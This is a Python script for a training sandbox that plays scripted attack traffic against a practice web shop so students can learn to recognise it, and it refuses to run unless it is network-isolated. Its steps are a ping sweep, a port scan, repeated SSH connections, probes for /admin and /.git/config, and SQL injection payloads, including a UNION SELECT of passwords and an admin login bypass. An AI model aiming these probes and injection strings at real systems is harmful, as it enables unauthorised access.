#!/usr/bin/env python3
"""
vela-attacker (RED, sandbox only). Plays a scenario's steps as live traffic
against the practice target, inside the sandbox network.

Hard rule 2: before doing anything it checks that it is sealed in the sandbox
(no default route, its address inside the sandbox range, nothing outside
reachable). If any check fails it refuses and exits. The network itself is the
real guarantee (internal Docker network, bridge with no host address); this
self-check is a second layer.

Modes (VELA_SANDBOX_ROLE):
  attacker  run the scenario steps in a loop and write progress for vela-replay
  client    normal background browsing, so students see what normal looks like
  missions  do nothing but wait; vela-sandbox runs one listed command at a time here

It needs no Linux capability (ADR 0006): the ping sweep uses the kernel's own
ping socket, and everything else is an ordinary connection.

Python standard library only. The step names match the scenario file's
generators (detego/replay/make_synthetic_pcap.py) so one scenario file drives
both the replayed and the live version.
"""
import ipaddress
import json
import os
import random
import socket
import struct
import sys
import time
import urllib.parse
import urllib.request

ROLE = os.environ.get("VELA_SANDBOX_ROLE", "attacker")
NET = ipaddress.ip_network(os.environ.get("VELA_SANDBOX_NET", "203.0.113.0/28"))
TARGET = os.environ.get("VELA_SANDBOX_TARGET", "203.0.113.5")
PROGRESS = os.environ.get("VELA_SANDBOX_PROGRESS", "/var/lib/vela/sandbox/progress.json")
STEP_SECS = float(os.environ.get("VELA_STEP_SECONDS", "40"))
PAUSE_SECS = float(os.environ.get("VELA_LOOP_PAUSE_SECONDS", "20"))
# Places that must be unreachable from the sandbox (lab, host, internet; documentation and common addresses).
OUTSIDE = [("192.0.2.1", 80), ("198.51.100.1", 80), ("172.17.0.1", 8040), ("192.168.88.1", 80), ("10.44.0.1", 80), ("10.44.0.10", 8040), ("10.0.0.1", 80), ("1.1.1.1", 443)]
UA_SCANNER = "sqlmap/1.8 (https://sqlmap.org)"
UA_BROWSER = "Mozilla/5.0 (X11; Linux aarch64) Firefox/140.0"


def refuse(msg):
    print("vela-attacker: REFUSING: " + msg, flush=True)
    sys.exit(2)


def my_addresses():
    out = []
    with open("/proc/net/fib_trie") as f:
        lines = f.read().splitlines()
    for i, line in enumerate(lines):
        if "/32 host LOCAL" in line and i:
            ip = lines[i - 1].split()[-1]
            if not ip.startswith("127."):
                out.append(ip)
    return sorted(set(out))


def sealed():
    """Return a list of problems; empty means sealed in the sandbox."""
    problems = []
    with open("/proc/net/route") as f:
        for line in list(f)[1:]:
            p = line.split()
            if len(p) > 2 and p[1] == "00000000":
                problems.append("a default route exists via %s" % p[0])
    addrs = my_addresses()
    if not addrs:
        problems.append("no address")
    for a in addrs:
        if ipaddress.ip_address(a) not in NET:
            problems.append("address %s is outside the sandbox range %s" % (a, NET))
    for host, port in OUTSIDE:
        s = socket.socket()
        s.settimeout(1.5)
        try:
            s.connect((host, port))
            problems.append("reached %s:%d outside the sandbox" % (host, port))
        except OSError:
            pass
        finally:
            s.close()
    return problems


def progress(step, label, generator):
    os.makedirs(os.path.dirname(PROGRESS), exist_ok=True)
    tmp = PROGRESS + ".tmp"
    with open(tmp, "w") as f:
        json.dump({"step": step, "label": label, "generator": generator, "started": time.time(), "role": ROLE}, f)
    os.replace(tmp, PROGRESS)


def http(path, method="GET", data=None, ua=UA_BROWSER):
    url = "http://%s%s" % (TARGET, path)
    body = urllib.parse.urlencode(data).encode() if data else None
    req = urllib.request.Request(url, data=body, method=method, headers={"User-Agent": ua, "Host": "leftcoastboardshop.example"})
    try:
        with urllib.request.urlopen(req, timeout=3) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except OSError:
        return None


def tcp_probe(host, port, timeout=0.3):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return True
    except OSError:
        return False
    finally:
        s.close()


def icmp_echo(host, seq=1):
    try:   # a ping socket: the kernel builds the packet, so no raw-network privilege is needed
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_ICMP)
    except OSError:
        return False
    s.settimeout(0.3)
    try:
        s.sendto(struct.pack("!BBHHH", 8, 0, 0, 0, seq) + b"vela", (host, 0))   # the kernel fills in id and checksum
        s.recv(64)
        return True
    except OSError:
        return False
    finally:
        s.close()


# ---- steps (names match the scenario file's generators) ----
def step_quiet():
    time.sleep(STEP_SECS)


def step_recon():
    hosts = [str(h) for h in NET.hosts()]
    up = [h for h in hosts if icmp_echo(h)]
    for seq in range(2, 8):   # a few more pings to each host that answered, like "ping -c"
        for h in up:
            icmp_echo(h, seq)
    print("vela-attacker: ping sweep found %d hosts" % len(up), flush=True)
    opened = [p for p in list(range(1, 1025)) + [3306, 8080] if tcp_probe(TARGET, p, 0.05)]
    print("vela-attacker: port scan of %s found open %s" % (TARGET, opened), flush=True)


def step_ssh():
    for _ in range(30):
        s = socket.socket()
        s.settimeout(2)
        try:
            s.connect((TARGET, 22))
            s.recv(64)
            s.sendall(b"SSH-2.0-vela-guess\r\n")
        except OSError:
            pass
        finally:
            s.close()
        time.sleep(0.3)


def step_web():
    for path in ("/", "/robots.txt", "/admin", "/backup.zip", "/.git/config"):
        http(path, ua=UA_SCANNER)
    for q in ("sunset", "' OR 1=1 --", "' UNION SELECT username, password FROM users --"):
        http("/search?q=" + urllib.parse.quote(q), ua=UA_SCANNER)
    http("/login", "POST", {"username": "admin' OR 1=1 --", "password": "x"}, ua=UA_SCANNER)


def step_objective():
    http("/admin/export")


def client_loop():
    while True:
        http(random.choice(["/", "/board/1", "/board/2", "/search?q=sunset", "/search?q=skate"]))
        if random.random() < 0.1:
            http("/login", "POST", {"username": "mira", "password": "sunflower7"})
        time.sleep(random.uniform(1, 4))


def load_steps():
    """Steps from the scenario file if PyYAML is present; otherwise scenario 001's order."""
    path = os.path.join(os.environ.get("VELA_SCENARIO_DIR", "/opt/vela/scenarios"), os.environ.get("VELA_SCENARIO", "001-left-coast-port-scan") + ".yaml")
    try:
        import yaml
        doc = yaml.safe_load(open(path))
        return [(s["label"], s.get("generator", "step_quiet")) for s in doc["steps"]]
    except Exception:
        return [("Quiet", "background"), ("Recon", "step_recon"), ("Password guessing", "step_ssh"),
                ("Web attack", "step_web"), ("Objective reached", "step_objective")]


def main():
    problems = sealed()
    if problems:
        refuse("not sealed in the sandbox: " + "; ".join(problems))
    print("vela-attacker: sealed in the sandbox (%s), role %s" % (", ".join(my_addresses()), ROLE), flush=True)
    if ROLE == "client":
        return client_loop()
    if ROLE == "missions":
        while True:
            time.sleep(3600)
    steps = load_steps()
    while True:
        for i, (label, gen) in enumerate(steps):
            progress(i + 1, label, gen)
            start = time.time()
            fn = globals().get(gen) if gen.startswith("step_") else step_quiet
            if not callable(fn):
                fn = step_quiet
            if fn is not step_quiet:
                fn()
            time.sleep(max(0, STEP_SECS - (time.time() - start)))
        time.sleep(PAUSE_SECS)


if __name__ == "__main__":
    main()
